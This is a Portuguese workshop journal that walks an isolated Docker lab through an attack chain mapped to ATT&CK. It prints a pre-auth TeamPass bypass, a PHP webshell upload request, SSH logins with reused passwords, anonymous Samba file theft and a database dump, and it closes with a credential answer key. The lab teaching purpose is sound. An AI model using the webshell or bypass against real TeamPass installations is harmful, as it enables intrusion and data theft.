# Caso de uso — a cadeia de ataque da BSDCorp, ponta a ponta

> **Diário da pesquisa**, publicado com edições mínimas (sem credenciais e sem caminhos pessoais). IPs e caminhos são os do lab original da palestra (FreeBSD em 192.168.122.215; BSDCorp em 192.168.150.43 e, depois, 192.168.122.43). No lab criado pelo `lab.sh`, o FreeBSD é 192.168.77.10 e a BSDCorp é 192.168.77.20. Arquivos internos citados e não publicados ficaram como registro histórico.

Este é o roteiro de ataque que a arquitetura da BSDCorp (ver `readme.md`) existe para viabilizar: a espinha narrativa do workshop. Ele amarra tudo — do primeiro pacote que o atacante (FreeBSD/Caldera) manda contra o site até a exfiltração dos dados do banco — com **comandos reais contra o código real** deste repositório, e o gabarito de credenciais/segredos do cenário no final.

Mesmo rigor do resto do projeto: cada passo traz um selo de status honesto.

- ✅ **Validado** — a vulnerabilidade do passo foi executada de verdade e com evidência registrada, **isoladamente no lab** (smoke-test). Isso **não** significa que o red team percorreu a cadeia: a operação até agora fez só a **entrada** (RCE não autenticado no TeamPass) + **um agente** (Sandcat); o resto é terreno projetado, a descobrir na operação (ver `plano-de-operacao.md`).
- 🧩 **Vetor implementado, exploração ainda não capturada** — o código/config que torna o passo possível já está no repositório e revisado, mas a execução do exploit em si ainda não foi capturada como evidência neste documento (é o próximo passo natural, ver "Pendências honestas").

> Datas e evidências: os passos ✅ marcados "(ensaio, 27/09)" vêm de `ensaio_local_docker.md`. Os passos **1 e 3** foram validados numa segunda execução real em **28/09/2026**, com a stack subida no host (`docker compose -p bsdcorp up -d`) e os testes apontados para o IP do container-pivô (`10.10.42.3`, rede `net_dmz`), porque a VM isolada `bsdcorp` não pôde subir nesse dia. (O passo 2 de 28/09 ainda era contra o **antigo `frontend`/`/diagnostico`**, não o TeamPass — a entrada via RCE no TeamPass 988j foi feita depois, entre 26 e 31/10.) A VM isolada não pôde subir nesse dia (o host estava com kernel atualizado sem reboot, sem o módulo `tun` — ver `readme.md`). Tudo **fonte: teste próprio, laboratório** (ver `referencias.md`).

---

## 0. Ponto de partida — o que o atacante enxerga

Do lado do atacante existe só a VM FreeBSD (`192.168.122.215`, rede libvirt `default`) rodando o Caldera. A rede da BSDCorp (`192.168.150.0/24`, VM `bsdcorp` em `192.168.150.43`) é **isolada** — sem rota direta a partir do FreeBSD. As únicas coisas alcançáveis são duas portas publicadas pelo host físico e reencaminhadas para o atacante:

```
http://192.168.122.1:8081/   →  teampass-web (TeamPass 3.1.4.30, o pivô)
http://192.168.122.1:5000/   →  vampi (direto, sem proxy)
```

(`teampass-web` escuta em `:80` dentro da VM e é publicado como `8081:80`; `vampi` escuta em `:5000` e é publicado 1:1; o host físico faz a ponte para a rede do FreeBSD — ver `readme.md`, camada "borda / DNAT", e a ressalva sobre o proxy em "Pendências honestas").

> **Atualização (19/10/2026):** até aqui, o pivô era um `frontend` próprio (Express) com um endpoint `/diagnostico` escrito de propósito para ser vulnerável (OS Command Injection), e a VAmPI era alcançada por proxy reverso desse mesmo container (`/api/*`). Esse container foi **removido** e substituído pelo TeamPass — ver passo 2 abaixo para o porquê. Duas consequências diretas: (1) a VAmPI não é mais proxiada, é alcançada direto na porta `5000`; (2) o RCE do pivô deixou de ser sintético e passou a depender de uma pré-condição real (sessão autenticada de papel baixo no TeamPass), o que introduziu o novo passo 2a.

Reconhecimento inicial revela duas superfícies independentes:

- **TeamPass** (`:8081`) — gerenciador de senhas colaborativo, tela de login. É o pivô.
- **VAmPI** (`:5000`) — API deliberadamente vulnerável, sem autenticação em vários endpoints de debug. A credencial que ela vaza é reusada **na lateralização** (SSH de `ana`, passo 3), **não** na entrada — a entrada no ambiente é o RCE não autenticado no TeamPass (passo 2).

---

## 1. Reconhecimento — VAmPI vaza usuários e senhas (fonte de credencial para a lateralização, não a entrada) ✅

**Máquina:** `vampi` (API deliberadamente vulnerável, `net_dmz`) · **ATT&CK:** T1592/T1589 (recon) → habilita T1078
**Falha:** Excessive Data Exposure (OWASP API3:2019 / API3:2023), sem autenticação.

A VAmPI expõe um endpoint de debug que devolve **todos** os usuários com a senha em texto puro:

```bash
curl -s http://192.168.122.1:5000/users/v1/_debug | jq .
```

Entre os registros vem o administrador — **`admin` / `pass1`**. Essa é a credencial que reaparece mais adiante (o mecanismo pedagógico central: reuso de credencial).

> Status: ✅ **validado (28/09/2026, stack no host)**. Depois de popular a base (`GET /createdb` → `{"message":"Database populated."}`), o `_debug` devolveu os usuários com senha em texto puro, incluindo o admin:
>
> ```json
> // GET http://10.10.42.3:5000/users/v1/_debug
> { "users": [
>     { "admin": false, "email": "mail1@mail.com", "password": "pass1", "username": "name1" },
>     { "admin": false, "email": "mail2@mail.com", "password": "pass2", "username": "name2" },
>     { "admin": true,  "email": "admin@mail.com", "password": "pass1", "username": "admin" }
> ] }
> ```
>
> Confirma `admin`/`pass1` — a credencial que reaparece no passo 3. **Nota (19/10/2026):** a captura original foi feita contra `/api/users/v1/_debug`, quando a VAmPI ainda era alcançada por proxy reverso do antigo `frontend`. Desde a troca do pivô (ver passo 2), a VAmPI é exposta direto na porta `5000` e o caminho correto é `/users/v1/_debug` (sem o prefixo `/api`) — mesma imagem, mesmo endpoint, só mudou o caminho de rede; a evidência acima segue válida como prova do vazamento.

---

## 2. TeamPass — RCE não autenticado (bypass de controle de acesso pré-auth → webshell) 🧩

**Máquina:** `teampass-web` (o pivô, nas 3 redes `net_dmz` + `net_interna` + `net_teampass_db`; a ponte do ataque é `net_dmz`↔`net_interna`) · TeamPass **3.1.4.30** (fixado via `GIT_TAG`, ver `docker/teampass/Dockerfile`)

> **Nota (07/11/2026) — correção de advisório.** Esta seção foi reescrita. A versão anterior descrevia a [GHSA-wwxq-c766-v93w](https://github.com/nilsteampassnet/TeamPass/security/advisories/GHSA-wwxq-c766-v93w) (um *path traversal autenticado* no mesmo `upload.files.php`) — advisório **errado**. A falha realmente explorada é a **GHSA-988j-pf6f-2m2r**, um RCE **não autenticado**: não depende de login, de sessão nem de reuso de credencial. O reuso de `pass1` continua no workshop, mas ancorado na **lateralização por SSH** (passo 3+), não na entrada do pivô. Por isso o passo 2 deixou de carregar `T1078`. **Procedência:** a 988j foi encontrada numa operação de red team autorizada (revisando o código do próprio TeamPass) e usada contra um cliente que o rodava — o engajamento rendeu dois RCEs; a palestra usa este, o mais simples.

### 2a. Bypass de controle de acesso pré-auth + habilitar upload arbitrário

**ATT&CK:** T1190 (Exploit Public-Facing Application) · **Falha:** três defeitos encadeados dão acesso administrativo **sem nenhuma sessão**.

1. `userAccessPage()` autoriza uma identidade vazia quando a `REQUEST_URI` contém `index.php` — a PoC apenas anexa `?index.php` à chamada.
2. `checkSession()` nunca rejeita uma identidade nula, porque seus guards usam `isset()`.
3. a checagem de `key` por ação passa quando o campo `key` é omitido (`null !== null` é `false`).

Com isso, as queries administrativas em `sources/*.queries.php` ficam acessíveis sem autenticação. A ação `save_option_change` (em `admin.queries.php`) é então usada para **(a)** apontar `path_to_files_folder` para um diretório servido pela web e **(b)** ligar `upload_all_extensions_file = "1"` (remove a whitelist de extensão).

> Status: 🧩 — **vetor implementado; o RCE em si foi obtido no lab** (deploy de agentes 26–31/10, ver `config_caldera_troubleshooting.md`). A sequência exata do bypass + flip de opções ainda não está capturada passo a passo nesta anotação. Não depende de login nem de credencial — a credencial `ana`/`pass1` migrou para o passo de lateralização (passo 3+).

### 2b. Upload do webshell → RCE

**ATT&CK:** T1190 (Exploit Public-Facing Application) · **Falha:** CWE-862 (Missing Authorization) + CWE-863 (Incorrect Authorization) + CWE-287 (Improper Authentication) + CWE-434 (Unrestricted Upload of File with Dangerous Type) + CWE-15 (External Control of System or Configuration Setting). Afeta `>= 3.0.10, <= 3.2.3.0`; corrigida na `3.2.3.1` ([GHSA-988j-pf6f-2m2r](https://github.com/nilsteampassnet/TeamPass/security/advisories/GHSA-988j-pf6f-2m2r)). Sem CVE. CVSS 3.1 **9.8 Crítico** (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`). A `3.1.4.30` do lab está dentro da faixa afetada.

Com as opções já alteradas no passo 2a, um POST para `sources/upload.files.php` (também sem autenticação, com o mesmo truque `?index.php`) grava um `.php` arbitrário — o nome vem do campo POST `name` — dentro do diretório servido pela web. Não é preciso nenhum path traversal: o `path_to_files_folder` já aponta para um diretório web e a whitelist de extensão já foi desligada.

```http
POST /sources/upload.files.php?index.php HTTP/1.1
Host: 192.168.122.1:8081
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="name"

shell.php
--X
Content-Disposition: form-data; name="file"; filename="a.png"
Content-Type: image/png

<?php echo 'PWN:'.shell_exec($_GET['c']); ?>
--X--
```

```bash
curl -s "http://192.168.122.1:8081/<path_to_files_folder-servido>/shell.php?c=id"
# esperado: PWN:uid=... gid=... (shell_exec rodando como o usuário do php-fpm)
```

O que faz o `.php` executar: a imagem oficial do TeamPass é **nginx + php-fpm** (`richarvey/nginx-php-fpm`, usada em `docker/teampass/Dockerfile`), cuja config tem `location ~ \.php$` passando qualquer `.php` ao php-fpm. Como o passo 2a apontou `path_to_files_folder` para um diretório servido por essa config e liberou todas as extensões, o webshell gravado ali é executado direto — sem precisar de path traversal nem de escapar de um diretório de anexos.

O container roda com `openssh-client` e `curl` instalados de propósito (`docker/teampass/Dockerfile`) — ferramentas de pivô pós-RCE, mesmo raciocínio do antigo `frontend` que este container substituiu.

**Por que isto é o pivô:** `teampass-web` é o **único** container que liga `net_dmz` e `net_interna` (também está em `net_teampass_db`, só o link do banco; ver `docker-compose.yml`). Executar código aqui coloca o atacante dentro da `net_interna`, que não tem nenhuma porta publicada e é inalcançável de fora (`internal: true`).

> Status: 🧩 — **vetor implementado; RCE obtido no lab** (deploy de agentes 26–31/10, ver `config_caldera_troubleshooting.md`). Validado em 19/10/2026 (stack no host): a imagem builda, o container clona o TeamPass na tag `3.1.4.30` (`git describe --tags` → `3.1.4.30` dentro do container) e a instalação responde (`GET /` → `302` para `install/install.php`, `200`). **Ainda falta:** documentar passo a passo a sequência bypass + flip de opções + upload com evidência capturada. O provisionamento de `ana`/`pass1` agora pertence ao passo de lateralização, não a este — ver "Pendências honestas".

---

## Modelo de alcance (importante para não enganar o público)

Uma vez com RCE no `teampass-web`, **todos os 5 containers da `net_interna` ficam diretamente alcançáveis** por IP/nome (Docker DNS resolve `workstation-financeiro`, `servidor-backup`, etc.). Ou seja: a "cadeia" não é uma sequência de saltos de *rede* — é uma sequência de **descoberta e credenciais**. Cada máquina só cai porque um erro de configuração específico entrega a chave da próxima. É exatamente esse ponto — movimentação lateral por credencial, não por falta de firewall interno — que o workshop quer ensinar.

Validação da alcançabilidade (do pivô, porta 22 de `workstation-financeiro`): **conectou** — ✅ `ensaio_local_docker.md`, passo 4 (testado contra o antigo `frontend`, mesma rede `net_interna` e mesmo papel de pivô que `teampass-web` assume agora; revalidar com o container atual é a pendência registrada acima).

---

## 3. workstation-financeiro — credencial reaproveitada ✅

**Máquina:** `workstation-financeiro` (usuário `ana`) · **ATT&CK:** T1078 (Valid Accounts), T1082/T1046 (Discovery)
**Falha:** a funcionária `ana` reusou a **mesma senha** do login web (a `pass1` do passo 1) no SSH da estação.

A partir do shell no `teampass-web`:

```bash
ssh ana@workstation-financeiro      # senha: pass1
```

(`workstation-financeiro/Dockerfile:14-15` cria `ana` com `echo "ana:pass1" | chpasswd`.) Daqui o atacante faz reconhecimento da `net_interna` (T1046) — varredura que revela as outras quatro máquinas.

> Status: ✅ **validado (28/09/2026)**. A senha `pass1` vazada da VAmPI autenticou por SSH como `ana`:
>
> ```text
> $ ssh ana@10.10.43.6   # senha: pass1
> [LOGIN OK] uid=1000(ana) gid=1000(ana) groups=1000(ana)  host=b25c1597cd8d
> ```
>
> Fecha o reuso de credencial ponta a ponta: mesma senha do login web → shell na estação. A alcançabilidade do container a partir do pivô já vinha validada no ensaio (passo 4).

---

## 4. workstation-ti — chave SSH privada sem senha 🧩

**Máquina:** `workstation-ti` (usuário `carlos`) · **ATT&CK:** T1552.004 (Unsecured Credentials: Private Keys)
**Falha:** senha fraca do `carlos` (`mudar123`) dá o acesso inicial; dentro, uma **chave privada sem passphrase** em `~/.ssh/id_ed25519`.

```bash
ssh carlos@workstation-ti           # senha: mudar123
cat ~/.ssh/id_ed25519               # chave ed25519, sem passphrase
```

(`workstation-ti/Dockerfile` cria `carlos:mudar123`; o `docker-compose.yml:39` monta `secrets/backup_id_ed25519` como `/home/carlos/.ssh/id_ed25519:ro`.) Essa chave é o que abre o servidor de backup.

> Status: 🧩 — a entrada em `workstation-ti` se dá por senha fraca guessável (`mudar123`), **não** por reuso da credencial da VAmPI; deixo isso explícito para não vender uma continuidade que o cenário não tem. A parte já provada é o que essa chave faz no passo 5.

---

## 5. servidor-backup — a relação de confiança que entrega a rede ✅

**Máquina:** `servidor-backup` (usuário `backupadm`) · **ATT&CK:** T1021.004 (Remote Services: SSH), T1078
**Falha:** o "servidor de backup" autoriza a chave do passo 4 e dá **sudo sem senha**.

```bash
ssh -i /home/carlos/.ssh/id_ed25519 backupadm@servidor-backup
sudo whoami        # -> root
```

(`docker-compose.yml:47` monta a **pública** correspondente como `authorized_keys` do `backupadm`; `servidor-backup/Dockerfile:21` dá `backupadm ALL=(ALL) NOPASSWD:ALL`.)

> Status: ✅ **validado** — `ensaio_local_docker.md`, passo 5: o SSH com a chave montada autenticou sem senha e `sudo whoami` devolveu `root`.
>
> Nota real: a permissão `0600` da chave montada dependeu de o UID de `carlos` (1000) coincidir com o UID do dono do bind-mount no host. Coincidiu duas vezes (host de dev e ensaio), mas **não é garantia do Docker** — reconferir na VM final, onde `sysadmin` também deve ficar com uid 1000.
>
> Nota de escopo: o Dockerfile chama o `backupadm` de "pivô que chega em qualquer lugar". Na prática, a confiança só está **cabeada** para dar root *no próprio* `servidor-backup` (via `sudo`) e é alcançada a partir do `carlos`. Os dois alvos finais (`servidor-arquivos` e `banco-de-dados`) **não** rodam `sshd` e **não** são atingidos por esta chave — caem pelos passos 6 e 7. Ver "Pendências honestas / inconsistência do diagrama".

---

## 6. servidor-arquivos — Samba: leitura anônima + SambaCry ✅ / 🧩

**Máquina:** `servidor-arquivos` (`vulhub/samba:4.6.3`) · **ATT&CK:** T1039 (Data from Network Shared Drive), T1210 (Exploitation of Remote Services)
**Duas falhas independentes no mesmo host.**

**(a) Compartilhamento aberto a convidado (T1039):** o `myshare` é `guest ok = yes` e `read only = no` (`servidor-arquivos/smb.conf:6-10`). Qualquer um lê os arquivos **sem autenticação** — e há um backup esquecido com a credencial do banco:

```bash
smbclient -L //servidor-arquivos -N
smbclient //servidor-arquivos/myshare -N -c 'get backup_db.conf backup_db.conf'
cat backup_db.conf     # db_host=banco-de-dados / db_user=root / db_password=Tr0car_D3p0is_2026!
```

> Status: ✅ **validado** — `ensaio_local_docker.md`, passo 6: `smbclient -N` lista e baixa `backup_db.conf` sem senha.

**(b) SambaCry, CVE-2017-7494 (T1210):** como o share é gravável e é um Samba 4.6.3 vulnerável, dá para carregar uma `.so` e obter RCE via `is_known_pipename` (módulo `is_known_pipename` do Metasploit). Isso demonstra *execução de código* no file server, além da simples leitura.

> Status: 🧩 — o acesso anônimo de leitura/escrita foi confirmado (passo 6 do ensaio), mas a **exploração RCE do CVE-2017-7494 em si ainda não foi executada** (`ensaio_local_docker.md`, "O que continua sem testar"). Notar: as portas 445/139 **não** estão publicadas no host — o exploit roda de dentro da `net_interna`, a partir do pivô/estações, como o cenário pressupõe.

---

## 7. banco-de-dados — o objetivo final ✅

**Máquina:** `banco-de-dados` (`mariadb:11`) · **ATT&CK:** T1005 (Data from Local System), T1041/T1567 (Exfiltration)
**Falha:** a credencial de root do banco estava no arquivo vazado do passo 6 (senha reaproveitada, sem rotação).

```bash
mysql -h banco-de-dados -u root -p'Tr0car_D3p0is_2026!' bsdcorp -e 'SELECT * FROM clientes;'
```

Retorna a tabela `clientes` com os 3 registros fictícios (nome, e-mail, número de cartão) — `banco-de-dados/init.sql`. Exfiltrar esses dados **encerra a operação**.

> Status: ✅ **validado** — `ensaio_local_docker.md`, passo 7: a senha do `backup_db.conf` bate com o `MYSQL_ROOT_PASSWORD` real (`docker-compose.yml:65`) e a query devolve os 3 registros.

**Quem chega no banco?** Quem obtém `backup_db.conf` (leitura anônima do Samba, passo 6a, ou via RCE do SambaCry, 6b) e usa a credencial de root. É o único caminho cabeado até o `banco-de-dados` — ele não tem SSH.

---

## Resumo: cadeia ↔ MITRE ATT&CK

| # | Máquina | Técnica ATT&CK | Erro de config explorado | Status |
|---|---|---|---|---|
| 1 | vampi | T1592/T1589 → T1078 | Excessive Data Exposure (`/users/v1/_debug`) | ✅ |
| 2 | teampass-web | T1190 (2a+2b) | RCE não autenticado: bypass de controle de acesso pré-auth + upload irrestrito (CWE-862/863/287/434/15, GHSA-988j-pf6f-2m2r) | 🧩 |
| 3 | workstation-financeiro | T1078, T1046 | senha web reaproveitada no SSH (`pass1`) | ✅ |
| 4 | workstation-ti | T1552.004 | senha fraca + chave privada sem passphrase | 🧩 |
| 5 | servidor-backup | T1021.004, T1078 | chave autorizada + `sudo NOPASSWD` | ✅ |
| 6 | servidor-arquivos | T1039, T1210 | share anônimo gravável + Samba 4.6.3 (SambaCry) | ✅ leitura / 🧩 RCE |
| 7 | banco-de-dados | T1005, T1041/T1567 | credencial de root vazada e reaproveitada | ✅ |

---

## Como isso vira uma operação no Caldera

O ponto pedagógico do workshop: a cadeia manual acima é o que o **Caldera orquestra** de forma repetível e rastreável até o ATT&CK. O plano (a implementar na fase de operação, ver `plano-de-acao.md`):

- **Agente** Sandcat rodando dentro dos containers Linux comprometidos da BSDCorp (Sandcat compila para Linux nativamente; os agentes já foram confirmados compilando também para FreeBSD — ver `config_caldera_troubleshooting.md`). O primeiro agente sobe no `teampass-web` logo após o RCE do passo 2b.
- Cada passo 3–7 vira uma **ability** do Caldera mapeada à técnica ATT&CK da tabela, encadeadas num **adversary profile** "BSDCorp lateral chain".
- O resultado de cada ability fica registrado e re-executável — fechando o ciclo "framework teórico (ATT&CK) → ação prática (ability) → evidência".

> Status: 🧩 planejado — nenhuma ability/adversary do Caldera foi criada ainda; esta seção define o alvo da fase de operação.

---

## Gabarito de credenciais e segredos do cenário

(Para o instrutor. Tudo fictício, gerado para o workshop.)

| Onde | Usuário | Segredo | De onde vaza |
|---|---|---|---|
| VAmPI (web) | admin | `pass1` | `/users/v1/_debug` |
| TeamPass (login) | ana | `pass1` | reuso da senha da VAmPI (passo 2a) |
| TeamPass (admin, só setup) | admin | definido no wizard de instalação (ver `readme.md`) | uso administrativo, não é vetor de ataque |
| workstation-financeiro (SSH) | ana | `pass1` | reuso da senha da VAmPI |
| workstation-ti (SSH) | carlos | `mudar123` | senha fraca guessável |
| chave de backup | — | `secrets/backup_id_ed25519` (sem passphrase) | `~carlos/.ssh/id_ed25519` |
| servidor-backup (SSH) | backupadm | a chave acima + `sudo NOPASSWD` | `authorized_keys` |
| banco-de-dados (MySQL) | root | `Tr0car_D3p0is_2026!` | `backup_db.conf` no share do Samba |
| VM host da BSDCorp | sysadmin | gerada pelo `lab.sh` (`./lab.sh credenciais`) | — |

---

## Pendências honestas

0. **Passo 2 (TeamPass) trocou de vetor em 19/10/2026 e ainda não tem exploração capturada.** O `frontend` com `/diagnostico` (RCE sintético, capturado ✅ em 28/09/2026) foi removido e substituído pelo TeamPass 3.1.4.30 — ver "Atualização (19/10/2026)" no `readme.md` para o porquê. O que já foi validado nesta sessão: build da imagem, clone real na tag `3.1.4.30` dentro do container, app respondendo e redirecionando para o instalador. O que falta, em ordem: (a) completar o wizard de instalação do TeamPass (DB `teampass-db`, conta admin); (b) capturar passo a passo o bypass pré-auth (`?index.php`) + o flip de opções (`save_option_change`) do passo 2a; (c) disparar o upload em `sources/upload.files.php` e capturar a execução do `.php` gravado (passo 2b); (d) revalidar a alcançabilidade `teampass-web → net_interna` com o container atual (o `ensaio_local_docker.md` só testou isso contra o antigo `frontend`). O login de `ana`/`pass1` **não** é mais pré-requisito do RCE (a 988j é não autenticada) — essa credencial é usada só na lateralização (passo 3).
1. **Captura de evidência dos passos 🧩 restantes.** Os passos 1 e 3 foram validados de verdade em 28/09/2026 (ver os blocos de saída acima) — o reuso da credencial `pass1` na VAmPI e no SSH está provado. Continuam **sem captura**: o passo 2 completo (ver item 0 acima), o passo 4 (entrada em `workstation-ti` e leitura da chave privada) e o passo 6b (RCE do SambaCry via `is_known_pipename`). Ressalva de ambiente: a validação de 28/09 rodou na stack subida **no host**, não na VM `bsdcorp` isolada (que não pôde subir por falta do módulo `tun` após um upgrade de kernel sem reboot); a validação de infraestrutura do TeamPass em 19/10/2026 também rodou no host, pela mesma razão prática — revalidar tudo na VM quando ela voltar a subir.
2. **Inconsistência do diagrama de arquitetura.** O `readme.md` (e o mermaid/artifact derivados) descrevem o `servidor-backup` como tendo "chave quase-root autorizada em **todas** as outras 4 máquinas". No `docker-compose.yml` isso **não** está cabeado: a chave só é aceita pelo próprio `servidor-backup`, e os alvos finais (`servidor-arquivos`, `banco-de-dados`) nem rodam SSH. O caminho real até o banco é a **credencial vazada** (passo 7), não a chave do backup. → **Decisão pendente:** ou (a) corrigir o texto/diagrama para refletir o que está cabeado, ou (b) cabear de fato a distribuição da chave do `backupadm` para os hosts com SSH, se quisermos sustentar a narrativa "chega em qualquer lugar".
3. **Proxy da borda.** O acesso do FreeBSD ao pivô (`teampass-web`) depende do encaminhamento no host físico; há uma pendência registrada de queda do proxy `socat` (commits `454394e`, `72b1b5d`). Revalidar `http://192.168.122.1:8081/` de dentro da VM FreeBSD antes de qualquer demonstração ao vivo.
4. **SambaCry RCE real.** Só a leitura/escrita anônima foi confirmada; o `is_known_pipename` do Metasploit contra o `vulhub/samba:4.6.3` ainda precisa ser executado de dentro da `net_interna`.

## Referências

- Evidência dos passos ✅: `ensaio_local_docker.md` (teste próprio, 2026-09-27) e as fontes lá citadas.
- Código-alvo real: `docker/` deste diretório (`docker-compose.yml`, `docker/teampass/Dockerfile`, os `Dockerfile` de cada máquina, `smb.conf`, `backup_db.conf`, `init.sql`).
- Mapeamento das técnicas: MITRE ATT&CK (ver `referencias.md`).
- CVE-2017-7494 (SambaCry): recipe do Vulhub (ver `readme.md`, máquina 4).
- [TeamPass (nilsteampassnet)](https://github.com/nilsteampassnet/TeamPass) — repositório oficial, tag `3.1.4.30` fixada no Dockerfile.
- [GHSA-988j-pf6f-2m2r](https://github.com/nilsteampassnet/TeamPass/security/advisories/GHSA-988j-pf6f-2m2r) — advisory oficial do RCE **não autenticado** (bypass de controle de acesso pré-auth + upload irrestrito via `sources/upload.files.php`) explorado no passo 2; afeta `>= 3.0.10, <= 3.2.3.0`, corrigido na `3.2.3.1`, sem CVE, CVSS 9.8. Publicado 16/10/2026. (A antiga referência à GHSA-wwxq-c766-v93w estava errada — era um path traversal *autenticado* diferente.)
